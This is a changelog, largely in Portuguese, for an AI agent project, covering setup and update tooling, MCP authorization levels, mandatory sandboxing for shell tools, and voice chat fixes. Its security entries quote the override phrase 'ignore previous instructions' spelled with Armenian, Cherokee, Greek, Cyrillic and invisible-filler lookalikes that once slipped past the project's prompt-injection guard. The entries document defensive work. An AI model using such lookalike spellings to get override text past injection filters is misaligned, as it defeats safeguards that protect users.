# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).

## [Unreleased]

## [0.5.5] - 2026-12-09

A v0.5.5 e uma versao de seguranca sobre a v0.5.4. As ferramentas que executam
codigo (`bash`, `run_tests`) passam a existir somente com isolamento verificado
por efeito, em todas as superficies, sem fallback para o host; os servidores MCP
passam a ser classificados pelo operador (`standard`, `agent`, `execution`) e uma
solicitacao delegada a outro agente nunca tem mais permissao do que a que a
originou; o servidor MCP ganha niveis de acesso com consulta como padrao; e o
`garra_agent` deixa de travar em resposta longa e de perder tool calls no
streaming. **Ha mudancas de comportamento que pedem migracao**: quem usava
`agent.bash_allowlist` para ter shell no host, quem tem servidores no `mcp.json`
e quem liga `allow_agent` no MCP HTTP deve ler `docs/mcp-authorization.md`,
secao 4, antes de atualizar. Instalacoes na v0.5.4 ou anterior que usam a
allowlist de shell ou pontes MCP para outros agentes devem atualizar. A versao
tambem traz o trabalho de instalacao e atualizacao assistidas (#2084, #2085,
#2086, #2089).

### Added
- **Garra Setup: escolhas e checkpoint pela casca Tauri, e matriz de plataformas publicada (#2084).** A casca do desktop ganha os comandos `setup_escolhas_ler/gravar` e `setup_checkpoint_ler/gravar`, que usam o mesmo `ConfigLoader::default_config_dir()` do sidecar e delegam validacao/formato ao `garraia-desktop-core::setup` (nada de regra duplicada na webview, nada de segredo no checkpoint). `docs/setup/matriz-plataformas.md` fixa o que cada pacote promete — artefato, estado e piso de SO por plataforma — e `scripts/setup/check_plataformas.py`, rodando no job `Matriz de plataformas do Setup`, falha quando a matriz cita job, artefato ou piso de glibc que o repositorio nao tem.
- **Escolhas do Setup governam a config efetiva da CLI (#2084).** `garraia-desktop-core::setup::ConfigEfetiva` reduz as escolhas persistidas em `setup-escolhas.json` a provedor/modelo/idioma/prompt nos mesmos rotulos do `config set-routing`; `write_config` le o documento antes de escrever e aplica a decisao nos tres caminhos, entao CLI e Desktop gravam a mesma configuracao. Garra Cloud nao inventa rota (login da nuvem e o dono) e documento ilegivel falha sem tocar no `config.yml` anterior.
- **Contrato compartilhado de escolhas do Setup (#2084).** Novo modulo `setup::escolhas` em `garraia-desktop-core`: destino (programa, dados e modelos separados, caminhos absolutos, distintos e sem o programa dentro de outra area), backend (Garra Cloud, online ou local, mapeado para o mesmo `set-routing` da CLI), identidade (nome padrao Garra e prompt opcional) e canal (Telegram, WhatsApp ou os dois) num documento versionado que recusa campo desconhecido e nao tem onde guardar segredo — so a presenca da credencial. `divergencias` compara duas versoes e devolve apenas as mudancas reais em ordem fixa; `aplicar` reabre no Setup so a etapa afetada e os seus dependentes. O idioma passa a cobrir EN/PT/ES/FR com codigo BCP-47 e persona propria.
- **Escolhas do Garra Setup passam a persistir e migram do onboarding antigo (#2084).**
  `setup::gravar_escolhas`/`ler_escolhas` gravam o documento versionado com a
  mesma troca atomica do checkpoint e validam antes de tocar no disco, entao um
  documento invalido nunca chega ao arquivo nem apaga o anterior. E
  `Escolhas::do_onboarding` preserva o que o `onboarding.json` legado prova — o
  canal WhatsApp e a sessao salva, quando o pareamento concluiu — sem inventar
  idioma, destino, backend ou modelo que aquele arquivo nao guarda.
- **Identidade estavel da instalacao e guarda de escrita do Setup (#2084).** Novo modulo `instancia` em `garraia-desktop-core`: a dona da pasta vem do arquivo `instalacao.id`, nao do caminho, e toda gravacao do Setup passa por uma unica funcao que exige que o destino seja a instalacao esperada. Pasta sem marcadores nao e criada nem substituida por vizinha (nao existe fallback de diretorio); pasta com configuracao e sem identidade exige adocao explicita, que nunca sobrescreve identidade existente; pasta de outra instalacao e recusada nomeando as duas. `gateway.lock` e `config_alheia*` nunca sao escritos, nome com separador de caminho ou hifen inicial e recusado antes de tocar em disco, pasta que e link simbolico nao recebe escrita, e o conteudo entra por arquivo temporario com renomeacao, reconferindo a identidade depois da escrita para que uma troca na janela de corrida descarte o temporario sem tocar no destino.
- **Reconciliação do checkpoint do Setup com o disco e o processo (#2084).** Antes de retomar, `Setup::reconciliar` compara o checkpoint com os fatos que a casca encontrou — versão do programa no destino, existência da raiz e da configuração efetiva, gateway em execução — e reabre só as etapas cuja evidência deixou de valer: versão diferente (ou programa ausente) reabre a preparação e o que depende dela, raiz ausente reabre o destino e a jornada inteira exceto o idioma, configuração ausente reabre o destino. Nada é relatado quando ainda não há evidência a perder (instalação nova), e um gateway já rodando é relatado como divergência sem reabrir etapa alguma, porque é a casca que não pode subir um segundo supervisor. O checkpoint passa à versão 2, grava a versão do programa com que a preparação foi validada e continua sem campo para segredo; `registrar_versao` reabre a preparação quando a versão muda e não faz nada quando ela se repete.
- **Contrato de estados e checkpoint do Garra Setup (#2084).** Novo modulo `setup` em `garraia-desktop-core`: as sete etapas da jornada (idioma, destino, preparacao, inteligencia, identidade, canal, teste de conversa) com dependencias explicitas, os estados nao iniciado / em andamento / aguardando acao / validado / falhou / cancelado / nao selecionado e o estado global pronto / incompleto / precisa de correcao. Mudar diretorio, provedor, modelo, credencial, identidade ou canal reabre so a etapa afetada e as que dependem dela, e a conclusao so e gravada com o teste de conversa validado — ao contrario do onboarding atual, que marca `concluido` antes de qualquer prova de resposta. O checkpoint nao tem campo para segredo, recusa campo desconhecido, e gravado com troca atomica e, na retomada depois de um crash, devolve a nao iniciada a etapa que estava em curso. Ainda nao ligado a casca Tauri.
- **Conclusão da atualização com as duas provas (#2085).** Novo módulo
  `garraia-desktop-core::instalacao::atualizacao` junta o executor transacional
  (`execucao`) e a verificação de preservação (`preservacao`) numa única porta de
  sucesso: `Atualizacao::concluir` só devolve `Ok` quando a versão relida é a alvo
  **e** os fingerprints de nome, prompt, idioma, credenciais, canais, dados, modelos
  e permissões continuam os mesmos (ou mudaram só nos itens declarados). Antes,
  `Transacao::confirmar("0.6.0")` sozinho aprovava a atualização com a chave do
  provedor perdida, e `verificar(..)` sozinho aprovava com a versão antiga no ar.
  As duas provas são sempre medidas: quando apenas uma falha o erro é o dela, quando
  as duas falham o resultado traz a divergência de versão e a lista completa de itens
  perdidos/alterados juntas. O estado da transação continua refletindo o fato da
  confirmação, que é o que decide o rollback. A atualização não abre com retrato
  incompleto (item não lido antes da troca é falha, não omissão) nem com versão alvo
  em branco.
- **Download retomável e cancelável no núcleo do Desktop (#2085).** Novo módulo
  `garraia-desktop-core::instalacao::download` decide a requisição a partir do parcial
  em disco — retoma do byte existente, pula o download quando o arquivo já tem o tamanho
  esperado e recomeça quando o parcial é maior que o total (arquivo de outra release).
  Cancelar preserva os bytes já baixados para a próxima tentativa, falha de rede mantém
  o progresso, chunk que ultrapassa o total é recusado sem consumir bytes e conteúdo
  recebido depois do cancelamento (ou da conclusão) é rejeitado. "Completo" significa
  pronto para verificar, nunca verificado: integridade continua sendo provada pelo
  verificador de artefato.
- **Executor transacional da troca de versão no núcleo do Desktop (#2085).** Novo
  `garraia-desktop-core::instalacao::execucao` guarda a ordem que a casca precisa
  respeitar ao atualizar: `Transacao` só libera a troca depois de um
  `ManifestoBackup` verificável (arquivos > 0 e hash do índice) e, quando os dados
  são de versão anterior, de uma migração validada — migração que falhou mantém a
  versão anterior no lugar. `confirmar` só conclui com a versão **realmente
  executada** igual à alvo, e `decidir_rollback` nunca restaura o binário antigo
  sobre dados já migrados que ele não sabe ler: nesse caso a decisão é
  `RecusadoDadosMigrados`, não uma volta silenciosa. 14 testes, 3 mutantes mortos.
- **Plano concreto de instalação e atualização no núcleo do Desktop (#2085).** Novo
  módulo `garraia-desktop-core::instalacao::plano` transforma o resultado do pré-voo em
  um plano ordenado de etapas — baixar, verificar artefato, instalar/substituir, criar
  atalho — com custo de download e de disco por passo. A elevação é pedida só onde é
  necessária: instalar por gerenciador nativo sempre, substituir binário apenas quando
  o destino é diretório do sistema, e nunca em download, verificação ou atalho. Troca
  de formato (deb → AppImage) inclui remoção prévia marcada como destrutiva, exigindo
  confirmação explícita em vez de remoção silenciosa. O plano recusa diretórios que se
  sobrepõem — configuração dentro do programa seria apagada no upgrade; programa dentro
  dos dados entraria no backup e sumiria na restauração — e recusa origem desconhecida
  em vez de prometer sobrescrita segura. Atualização não inclui etapa que reescreva
  configuração: os dados são preservados fora da substituição do binário.
- **Pré-voo de instalação e atualização no núcleo do Desktop (#2085).** Novo módulo
  `garraia-desktop-core::instalacao` classifica de onde veio a instalação encontrada
  (`.deb`, `.rpm`, AppImage, `.dmg`, MSI, NSIS ou binário copiado à mão) a partir de
  observações injetadas, decide a estratégia de atualização por origem — arquivos de
  gerenciador nativo nunca são sobrescritos pelo updater Tauri — e recusa a
  classificação quando dpkg e rpm reivindicam o mesmo arquivo. Uma troca de formato
  (deb → AppImage, rpm → deb) passa a exigir remoção prévia explícita, e o pré-voo
  separa bloqueios obrigatórios (espaço com limite inclusivo, arquitetura com
  `x86`/`x86_64` distintos, processo em execução) de avisos opcionais (porta ocupada).
- **Preservação da configuração na atualização (#2085).** Novo módulo
  `garraia-desktop-core::instalacao::preservacao` é o portão entre "a troca de versão
  aconteceu" e "a atualização deu certo": a casca lê nome, prompt, idioma, credenciais
  (cofre incluído), canais, dados, modelos e permissões antes e depois de executar o plano
  e entrega os dois retratos ao verificador, junto com a lista do que a atualização pode
  mudar de propósito (`Item::TODOS` fixa os oito itens exigidos pela issue). Item que
  desaparece, muda sem autorização, ou aparece depois com carimbo em branco reprova a
  atualização — e todos os problemas são relatados de uma vez, não só o primeiro. O
  retrato reduz cada valor a um fingerprint SHA-256 na entrada (`Retrato::definir`) e o
  `Debug` dele lista só os itens observados: dá para provar igualdade sem expor prompt,
  token ou chave em log, mensagem de erro ou tela de diagnóstico.
- **Rollback decidido por compatibilidade de dados no Setup (#2085).** Novo módulo
  `garraia-desktop-core::instalacao::recuperacao` decide se dá para voltar de uma
  instalação/atualização já executada sem quebrar a instalação. Dados no mesmo esquema
  trocam apenas o binário; dados migrados para um esquema mais novo só voltam com um
  backup verificado (digest conferido no manifesto) e a restauração dos dados acontece
  **antes** do binário; sem binário anterior, sem backup verificado ou com esquema
  inesperado a resposta é recusar o rollback e seguir com correção em vez de restaurar
  um binário incompatível. A decisão é uma função pura, sem I/O nem elevação, e devolve
  os passos na ordem executável para a casca.
- **Sondagem do sistema para o pré-voo (#2085).** `garraia-desktop-core::instalacao::sonda`
  obtém as observações que a classificação de origem consome, sem espalhar `Command` pela
  casca: só `dpkg`, `rpm` e `reg` são executados, com argumentos em vetor (sem shell), e
  cada código de saída tem um significado fixo — `0` pertence, `1` não pertence, qualquer
  outro ou processo morto por sinal é **indeterminado** e vira `ErroSonda`, nunca "não
  pertence". Um gerenciador ausente do host conta como "não pertence" (Debian não traz
  `rpm`); um gerenciador presente que falhou não. `$APPIMAGE` exportado vence os
  gerenciadores, e o bundle do macOS é reconhecido pelo componente inteiro `*.app`
  (`/x/Garra.app.d/...` não é bundle).
- **Trava de instalação por diretório (#2085).** `garraia-desktop-core::instalacao::trava`
  impede que dois assistentes de instalação escrevam no mesmo diretório ao mesmo tempo:
  arquivo `instalacao.lock` criado de forma atômica e exclusiva, com dono (`pid` e
  instante) e sem dado sensível. Reentrar pelo mesmo processo é idempotente (voltar uma
  etapa não é concorrência); liberar recusa apagar a trava de outro dono; trava órfã só é
  recuperada quando a casca comprova que o processo morreu, porque recuperar por idade
  corromperia uma instalação em andamento. Arquivo ilegível falha fechado — não autoriza
  assumir nem apagar.
- **Assistente do Setup com trilha, textos em quatro idiomas e retomada (#2086).** Novo modulo `setup::assistente` em `garraia-desktop-core`: a trilha e derivada do estado real do `Setup` (etapa deliberadamente pulada sai da jornada mas pode ser reaberta), voltar/avancar movem apenas o cursor preservando as escolhas, e mudar uma escolha reabre so as etapas dependentes que tinham evidencia, reposicionando a jornada na primeira pendente. Os rotulos de interface em EN, PT-BR, ES e FR ficam numa struct (idioma novo sem uma das chaves nao compila), e o resumo final separa etapas concluidas de pendentes pelo estado da maquina, sem porcentagem inventada.
- **Garra Setup: restaurar o prompt padrao e acao separada (#2086, S03).** O contrato de escolhas (`garraia-desktop-core::setup::Identidade`) ganha `prompt_padrao` e `restaurar_prompt_padrao()`, e a configuracao efetiva passa a carregar `PromptEfetivo` (`Preservar` | `Definir` | `RestaurarPadrao`). Campo vazio continua preservando o `agent.system_prompt` existente (upgrade nao sobrescreve); so o pedido explicito de restaurar apaga o prompt gravado, e o runtime volta ao padrao dele. O pedido vale uma vez: depois de gravar o `config.yml`, o writer da CLI tira o pedido das escolhas, entao um prompt definido depois sobrevive aos upgrades seguintes. Pedir as duas coisas ao mesmo tempo e recusado na validacao. Documentos `setup-escolhas.json` antigos continuam validos (campo ausente = `false`).
- **Contrato dos provedores online no núcleo do Desktop (#2089).**
  Novo `garraia-desktop-core::instalacao::provedor_online` fixa quais métodos cada
  provedor pode oferecer — ChatGPT pelo login oficial, OpenAI e Claude por chave de API,
  OpenRouter por chave ou navegador com PKCE, e Claude **não** por navegador enquanto não
  houver integração oficial. `verificar_resposta` só valida resposta completa do provedor e
  do modelo escolhidos: status 401/403, 404 e 429 viram falhas distintas, `finish_reason:
  length` é stream interrompido, HTML com 200 não passa, e qualquer divergência de provedor
  ou modelo é `FallbackOculto` em vez de sucesso. `Validacao` separa credencial, acesso ao
  modelo e inferência, exige o mesmo modelo nas três etapas e zera o passo em troca de conta,
  expiração ou consentimento incompleto. 14 testes, dois mutantes mortos.
- **O servidor MCP ganha niveis de acesso, com consulta como padrao (#2139).**
  `GARRAIA_MCP_ACCESS_LEVEL` = `consultation` | `read_only` | `restricted_execution`.
  Em `read_only` o `garra_agent` so registra `file_read`; valor desconhecido cai em
  `consultation`. Com o nivel declarado, `GARRAIA_MCP_ALLOWED_DIRS` e obrigatorio e
  raiz ampla (`/`, `/tmp`, um volume, o home, diretorio-ponto do home) e recusada.
  Sem a variavel, `GARRAIA_MCP_ENABLE_TOOLS` segue valendo como antes. O `.mcp.json`
  do repositorio deixa de ligar o agente completo.
- **Autorizacao por categoria de servidor MCP, com autorizacao transitiva para agentes (#2141).**
  Cada entrada do `mcp.json` ganha `kind`: `standard` (servidor MCP convencional — nenhum
  protocolo proprio da Garra e exigido; entram so as tools listadas em `allowed_tools`, as de
  escrita so se tambem estiverem em `write_tools`, e um programa local so com
  `trust_local_process: true`), `agent` (ponte para outro agente: `delegation_level` dentro do
  nivel da superficie e prova, com a chave da instalacao, de que aplica concessoes; toda
  chamada leva no `_meta` uma concessao selada e de uso unico) ou `execution` (como `agent`,
  so em superficie com sandbox verificado). **Quebra de comportamento:** uma entrada sem
  `kind` deixa de dar tools ao gateway (o `filesystem` de referencia dispensa); uma tool cuja
  descricao ou schema muda depois de autorizada sai ate o gateway reiniciar. O `garra_agent`
  aceita concessao (`_meta`, argumento `delegation` no MCP HTTP ou `GARRAIA_DELEGATION`) e o
  MCP HTTP ganha `gateway.mcp_http.agent_access_level` (padrao `consultation`). A CLI do
  operador (`garra mcp call`) nao muda.

### Fixed
- **Piso de eco calibrado pela pausa inicial do TTS (#2065).** O guarda de eco media
  o piso só nos primeiros 400 ms de cada reprodução. Quando o áudio sintetizado
  começa numa pausa, essa janela via apenas o ruído da sala: o piso ficava baixo
  demais e o eco do alto-falante, que chega junto com a fala, era contado como fala
  do usuário, cortando a resposta. A calibração agora acompanha a pausa inicial
  medida no próprio buffer tocado (teto de 1,2 s); silêncio do usuário não adia a
  janela e o onset deliberado de 350 ms acima do eco continua valendo.
- **Eco residual entre frases nao rearma o barge-in (#2065).** O guarda de eco do
  chat de voz web era descartado assim que a reproducao parava. Num turno ainda em
  transmissao, a cauda do alto-falante podia disparar o onset historico de 120 ms e
  cortar a resposta antes da proxima frase. O guarda agora sobrevive 500 ms depois do
  ultimo sample e mede o piso de eco a cada nova reproducao; interromper de proposito
  continua exigindo fala sustentada acima do eco.
- **TTS local com `data` de tamanho provisorio nao corta mais a resposta (#2065).**
  Um sintetizador local que transmite WAV pode gravar no cabecalho o tamanho do
  primeiro bloco (ou `0xFFFFFFFF`) em vez do total. O gateway repassava esses bytes
  como estavam, e o `decodeAudioData` do navegador decodificava so o prefixo
  declarado — a fala parava no meio com o texto ainda chegando. O caminho
  `provider == "local"` agora corrige os tamanhos de `RIFF` e `data` para os bytes
  realmente presentes. Arquivos corretos passam byte a byte sem alteracao; um
  `data` seguido de outro chunk real e reconhecido como valido; e bytes que nao
  sao `RIFF`/`WAVE` seguem o comportamento anterior, sem novo modo de falha.
- **O `latest.json` do updater passa a sair com as notas da release (#2075).** O gerador era chamado antes de `RELEASE_NOTES.md` existir e sem `--notes`, então toda release publicava `"notes": ""` no manifest do atualizador. O passo passou a rodar depois da geração das notas e recebe `--notes-file RELEASE_NOTES.md`, com falha fechada: arquivo ausente ou vazio derruba o job em vez de publicar um manifest mudo. Nenhuma superfície do app ficava quebrada por isso — o efeito era latente, no diálogo de atualização do desktop.
- **Gate de assets da release deixa de dar verde falso com `cp` entre aspas,
  destino renomeado ou nome que ninguem encena (#2078).** O `check_files.py` so
  reconhecia `cp <caminho>/<nome> release/`; um asset publicado por
  `cp "…/bin" release/` ou `cp …/bin release/nome-publicado` passava sem estar
  na lista `files:` do upload, que e exatamente o defeito da v0.4.4. O `cp`
  agora e lido como comando (aspas, flags e renomeio contam o nome que aparece
  em `release/`), e passos sem nome estatico (variavel, array, glob) sao
  listados como nao verificaveis em vez de parecerem cobertos. O sentido
  inverso tambem e verificado: uma entrada literal da lista que nenhum passo do
  job da release escreve em `release/` nunca vai subir, porque o softprops a
  pula em silencio com `fail_on_unmatched_files: false`. O que continua aceito
  e a entrada que o workflow sabe produzir e a build best-effort nao gerou;
  globs da lista (`release/*.dmg`) nao sao avaliados nesse sentido.
- **Validação de diretórios do Setup recusa `..` e dobra a caixa no Windows (#2085).**
  `validar_diretorios` passou a rejeitar qualquer caminho com componente `..`: o
  alvo real deixava de corresponder aos componentes comparados, então
  `.../outro/../programa/dados` escapava da checagem de sobreposição e o upgrade
  apagaria a configuração junto com o programa. A comparação entre os três papéis
  (programa, dados, modelos) agora usa uma chave que, no Windows, ignora a caixa —
  `C:\Garra` e `c:\garra` são o mesmo diretório no filesystem, embora
  `Path::starts_with` os distinga. No Unix a caixa continua significativa e
  caminhos que só diferem nela seguem aceitos como distintos.
- **A espera do gateway de teste nao disputa mais a porta do servidor e falha com a causa (#2126).**
  Os tres binarios que sobem o `GatewayServer` inteiro (`auth_test`,
  `gateway_integration`, `voice_e2e_test`) sondavam a prontidao fazendo `bind` na
  porta do proprio servidor a cada 100 ms, descartavam o erro do `run()` e saiam
  calados no teto de 30 s. Foi assim que a `main` ficou vermelha em `6af2886a`
  com `ConnectionRefused` e nenhuma linha dizendo por que o servidor nao subiu. A
  espera agora e uma so (`tests/gateway_de_teste/`): sonda por `GET /health`
  esperando `ok`, e boot que falha ou teto estourado reprovam o teste com o
  motivo. So teste: nenhum codigo de producao muda, e a causa da falha de
  `6af2886a` segue desconhecida ate o proximo run trazer a mensagem.
- **O `garra_agent` nao trava mais em resposta longa (#2138).** Os eventos
  do turno iam para um canal limitado (512) que so era drenado depois do turno; o
  runtime espera cada envio, texto incluido, entao o 513o evento travava o
  produtor com o modelo ja tendo respondido e a chamada morria no `timeout`. Com
  um modelo local a ~150 tokens/s isso pegava quase toda resposta final. O turno e
  o dreno agora rodam juntos (`agente_mcp.rs`).
- **Argumentos de chamadas de tool intercaladas no streaming vao para a chamada certa; o prompt
  do modo leitura so descreve o que o nivel tem (#2138).** As chamadas sao montadas por
  `index` e id; um servidor que manda toda chamada com `index: 0` e ids diferentes tambem e
  tratado como chamadas distintas.
- **Duas chamadas de ferramenta no mesmo turno de streaming rodam as duas (#2138).**
  Um stream OpenAI-compatible (llama-server, vLLM) entrega a chamada 0, depois a
  chamada 1, e um unico fim no `finish_reason`. O inicio da segunda apagava a
  primeira: so a ultima rodava e o modelo nunca recebia o outro resultado. A
  chamada pendente agora e fechada quando a seguinte comeca (`runtime.rs`).

### Security
- **Sosia armenio e cherokee nao parte mais o padrao do guard de injecao
  indireta (#2052).** `ign<U+0585>re previous instructions` saia `None`, sem
  motivo e sem banner, porque as letras armenias e cherokee que desenham a
  mesma letra latina nao dobravam na copia de casamento — o mesmo buraco que
  os sosias cirilicos e gregos tinham. A tabela nova sai do `confusables.txt`
  do UTS #39 filtrado para os dois blocos e para os mapeamentos de um caractere
  para uma letra ASCII: armenio `օ ո ս հ ց ա յ ւ` e as formas maiusculas do
  silabario cherokee (`Ꭹ` para `y`, `Ꭱ` para `r`, `Ꮶ` para `k`, ...), que
  minusculizam para outra letra cherokee (`Ꭹ` → `ꭹ`) e por isso sao procuradas
  primeiro na forma crua. O texto entregue ao modelo nao muda.
  As letras **nao** entram na contagem: pagina em armenio ou em cherokee
  continua sem banner, e a pagina com o padrao escondido sai `Low` (banner
  presente, porque `is_suspicious()` e `>= Low`), nao `High`. Contar sosias de
  outra escrita misturados a texto latino muda o limiar do banner e segue como
  decisao do dono.
- **Sosia grego nao parte mais o padrao do guard de injecao indireta (#2052).**
  `ign<U+03BF>re previous instructions` saia `None`, sem motivo e sem banner, porque
  as letras gregas que desenham a mesma letra latina (`ο`, `ι`, `ρ`, `ν`, `α`, `κ`,
  `τ`, `υ`, `χ`, `ε` e o sigma lunar) nao dobravam na copia de casamento — o mesmo
  buraco que os sosias cirilicos tinham. A copia de casamento passa a dobrar essa
  lista curta depois da decomposicao NFKD, e o texto entregue ao modelo nao muda.
  As letras gregas **nao** entram na contagem: pagina em grego continua sem banner,
  e por isso a pagina com o padrao escondido sai `Low` (banner presente, porque
  `is_suspicious()` e `>= Low`), nao `High` — contar sosias gregos misturados a
  texto latino muda o limiar do banner e segue como decisao do dono.
- **Cofre de credenciais do Setup com troca verificada**: o contrato de S04 (#2087) entrega `Alvo`/`Segredo`/`Cofre` e `substituir()`, que valida o valor em memória, grava, **relê** e reverte para a credencial anterior quando a releitura diverge — nada cai para texto aberto e nenhum diagnóstico carrega o segredo. O estado visível para a UI (`configurado`/`expirado`/`bloqueado`/`ausente`/`não configurado`) vem de `observar()`, que nunca devolve o valor, e `acao_para()` decide o desbloqueio gráfico, a alternativa criptografada ou a correção de permissões — sem variante que grave em texto aberto. Adaptadores de Windows/macOS/Linux entram em fatia própria. Releitura que **falha** depois da escrita (cofre que tranca sozinho) também reverte, e quando a própria reversão falha o erro é `EstadoIncerto` — nunca um erro que afirme que a credencial anterior continua válida.
- **`bash` e `run_tests` so existem com isolamento verificado; a allowlist nao abre mais o host (#2140).**
  Em todas as superficies (gateway e canais, `garra mcp-server`, MCP HTTP, `garra chat`) as
  duas tools so sao registradas quando `agent.sandbox` passa numa verificacao por efeito:
  runtime `docker`/`podman` rootless, imagem ja na maquina e um container de sonda sem arquivo
  do host, sem mount alem do diretorio de trabalho, sem socket de engine e sem rede. Qualquer
  falha deixa a tool fora, sem fallback para o host. **Quebra de comportamento:**
  `agent.bash_allowlist` sozinha deixa de ligar o `bash` no host (o modo allowlist-only da
  0.5.4); `execution.profile = isolated-pod` e recusado em processo com grupo privilegiado
  (`docker`, `lxd`...) ou socket de engine gravavel; o `garra chat` sem sandbox nao tem shell;
  Docker rootful nao e aceito como sandbox.
- **`serde_json` 1.0.154 → 1.0.157 por dois advisories do RustSec (RUSTSEC-2026-0649, RUSTSEC-2026-0650).** O 1.0.154 entra nas duas faixas afetadas (`>= 1.0.131` e `>= 1.0.29`): desserializar `RawValue` a partir de `Map` pulava validação de JSON e o parse de `Value` de entrada não confiável podia estourar a pilha. O patch é `>= 1.0.157`; a atualização é só de dependência (2 linhas no `Cargo.lock`, sem troca de feature ou API), e `cargo deny check advisories` passa a reportar `advisories ok`. Nenhuma exceção nova em `deny.toml`.

## [0.5.4] - 2026-12-05

A v0.5.4 e uma versao de manutencao sobre a v0.5.3. Ela fecha as duas levas de
advisories publicadas no inicio de dezembro — treze para o `wasmtime` 51.0.0 e
tres no `websocket-driver` do site —, renova as excecoes temporarias de
`unmaintained` com prazo novo, endurece o guard de injecao indireta para
sosias cirilicos e para letras latinas sem decomposicao, corrige o corte
acidental da resposta falada no Voice Chat web e leva o modo de conversa por
voz ao app Android. O `rmcp` sobe para 3.12.0, a primeira linha em que o
`chrono` e opcional. Nenhuma migracao de configuracao e necessaria.

### Added
- **Modo de conversa por voz no app Android (#2066).** Um botao novo na barra
  do chat liga o modo: o usuario segura o microfone, a fala e transcrita
  (`POST /api/stt`) e enviada direto ao agente, e a resposta aparece em texto
  como antes e tambem e falada (`POST /api/tts?fallback=false`). A resposta e
  dividida em trechos de ate 400 caracteres nas fronteiras de frase, sem
  markdown nem blocos de codigo; o trecho seguinte e sintetizado enquanto o
  atual toca, e so comeca a tocar quando o atual termina, entao uma resposta
  de varias frases toca ate o fim. Parar a fala (botao "Parar"), apertar o
  microfone de novo ou desligar o modo interrompem a reproducao. Se o runtime
  nao tem TTS (503) ou o audio falha, um aviso diz isso e o texto continua no
  chat; microfone negado mostra o erro de permissao e o campo de texto segue
  disponivel. Nova dependencia: `audioplayers` 6.8.

### Changed
- **O `rmcp` deixa de puxar o `chrono` (#1938).** O `rmcp` sobe de 3.9.0 para
  3.12.0, a primeira versao em que o `chrono` e opcional, e passa a ser
  declarado com `default-features = false` mais as features `base64`, `macros`
  e `server`: o mesmo conjunto de antes, menos o `chrono`. O `schemars` perde
  junto a feature `chrono04`. O `chrono` continua no `Cargo.lock` por
  `teloxide-core`, `rrule`, `sqlx` e pelo nosso proprio codigo, entao a excecao
  de RUSTSEC-2026-0543 segue necessaria; o que sai sao duas arestas do grafo
  (terceira fatia do item 3 da ADR 0028). O bump tambem traz as correcoes do
  `rmcp` 3.10 a 3.12 no cliente e no servidor MCP, entre elas o teto de
  paginacao em `list_all_*`, o limite no corpo de respostas Streamable HTTP e
  a recusa de metodos de capacidade nao anunciada.

### Fixed
- **No Voice Chat web, eco do alto-falante e ruido curto deixam de cortar a resposta falada (#2065).** Durante a reproducao, o inicio de um turno por voz passa a exigir 350 ms de fala sustentada acima do eco medido nos primeiros 400 ms da frase, em vez dos 120 ms no piso absoluto usados fora da reproducao. O guarda e defendido como medida defensiva, nao como causa raiz demonstrada do relato: interromper pelo botao e falar por cima continuam funcionando, mas o criterio de tocar a resposta ate o fim ainda depende de escuta fisica com alto-falante.

### Security
- Os ignoraveis por padrao fora de `Cf` entram na lista unica de invisiveis do `garraia-common` (#1909): os preenchedores `U+034F`, `U+115F`, `U+1160`, `U+17B4`-`U+17B5`, `U+3164` e `U+FFA0`, e os pontos reservados `U+2065`, `U+FFF0`-`U+FFF8`, `U+E0080`-`U+E00FF` e `U+E01F0`-`U+E0FFF`. Um preenchedor hangul no meio de `ignore previous instructions` partia o padrao do guard de injecao indireta sem deixar rastro na tela; agora o padrao casa, o caractere e contado e sai do texto entregue ao modelo. O `U+034F`, que antes saia so da copia de casamento, agora tambem sai do texto devolvido por `sanitize_indirect`. O eco do git troca esses caracteres por `?` e o texto da placa serial, por espaco. Seletores de variacao e seletores mongois seguem de fora, e um teste confere a lista contra `Default_Ignorable_Code_Point`.
- **Excecoes de `unmaintained` renovadas com prazo novo (#1938, #1667).** As
  seis excecoes temporarias do `deny.toml` venciam em 2026-12-31, e o
  `cargo-deny` passaria a reprovar toda PR em 2027-01-01. Nenhuma tem saida
  upstream hoje, conferido no crates.io em 2026-12-02. `chrono` e `chrono-tz`
  (RUSTSEC-2026-0543/0555) vao ate **2027-06-30**, com a evidencia da ADR 0028:
  `teloxide-core` 0.13.0 e `rrule` 0.14.0 exigem `chrono` sem feature que o
  desligue. `zvariant`, `zbus_names` e `zvariant_derive`
  (RUSTSEC-2026-0370/0371/0372) vao ate **2027-03-31**: o
  `tauri-plugin-notification` 2.8.1 segue a versao mais nova e declara
  `zbus ^5`. `astral-tokio-tar` (RUSTSEC-2026-0440, so em testes) vai ate
  **2027-03-31**: o `testcontainers` 0.28.0 ainda depende dele. Nenhuma e
  vulnerabilidade nem `unsound`, nenhuma excecao nova entrou, e o verificador
  de prazo continua reprovando o CI no vencimento.
- **Sosia cirilico com diacritico passa a contar como sosia no guard de
  injecao indireta (#2052).** Uma letra cirilica pre-composta cuja base e um
  sosia da tabela (`U+04E6`, `U+04E7`, `U+0451`, `U+0457`) ja dobrava no
  padrao, porque a copia de casamento decompoe antes de dobrar, mas a contagem
  de sosias so olhava a letra nua. Com isso `IGN<U+04E6>RE PREVIOUS
  INSTRUCTIONS` saia `Low`, enquanto a mesma letra escrita decomposta
  (`U+041E` + `U+0308`) saia `High`. A contagem agora olha a letra base da
  decomposicao canonica, e as duas grafias saem `High`. Texto puramente
  cirilico (`всё`, `її`) segue sem banner, e letra latina acentuada nao conta.
  Uma palavra cirilica cujo unico sosia tem diacritico, citada em texto latino
  (`Tolstoy (Ёж)`), passa a ganhar banner `Low`, como a mesma palavra escrita
  decomposta ja ganhava. O texto entregue ao modelo nao muda.
- **Sosia cirilico em maiuscula deixa de esconder o padrao do guard de injecao
  indireta (#2052).** A tabela de sosias cirilicos do
  `garraia-security::injection` so tinha as formas minusculas, e a copia de
  casamento so e passada para minuscula depois da dobra. Com isso
  `IGN<U+041E>RE PREVIOUS INSTRUCTIONS` (O cirilico) ou `Ignore
  <U+0420>revious instructions` (R cirilico) saiam com nivel `None`, sem
  nenhum motivo: o padrao nao casava e o caractere nao era contado. As dez
  formas maiusculas da tabela agora dobram e contam como as minusculas, e o
  mesmo texto sai `High` com os dois motivos. Texto puramente cirilico, em
  maiuscula inclusive, segue sem banner. Uma palavra cirilica em caixa alta
  dentro de texto latino (`Moscow (МОСКВА)`) passa a ganhar banner `Low`, como
  a mesma palavra em minuscula ja ganhava. O texto entregue ao modelo nao muda.
  Sosias de outros alfabetos (grego, armenio, cherokee) continuam fora do
  alcance, e cirilico pre-composto com diacritico (`U+04E6`) dobra no padrao
